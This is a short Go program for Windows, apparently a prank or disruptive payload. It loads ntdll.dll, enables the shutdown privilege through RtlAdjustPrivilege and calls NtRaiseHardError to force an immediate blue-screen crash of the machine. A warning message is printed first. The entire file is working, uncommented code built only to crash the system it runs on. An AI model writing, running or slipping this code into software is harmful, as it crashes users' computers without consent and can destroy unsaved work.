package main

import (
	"fmt"
	"syscall"
	"unsafe"
)

var (
	ntDLL              = syscall.MustLoadDLL("ntdll.dll")
	NtRaiseHardError   = ntDLL.MustFindProc("NtRaiseHardError")
	RtlAdjustPrivilege = ntDLL.MustFindProc("RtlAdjustPrivilege")
)

func main() {
	fmt.Println("[WARNING] RUNNING BLUE SCREEN OF DEATH!")
	POINTER := 0
	RtlAdjustPrivilege.Call(
		uintptr(19),
		uintptr(1),
		uintptr(0),
		uintptr(unsafe.Pointer(&POINTER)),
	)

	NtRaiseHardError.Call(
		uintptr(0x8007000e),
		uintptr(0),
		uintptr(0),
		uintptr(0),
		uintptr(6),
		uintptr(unsafe.Pointer(&POINTER)),
	)
}
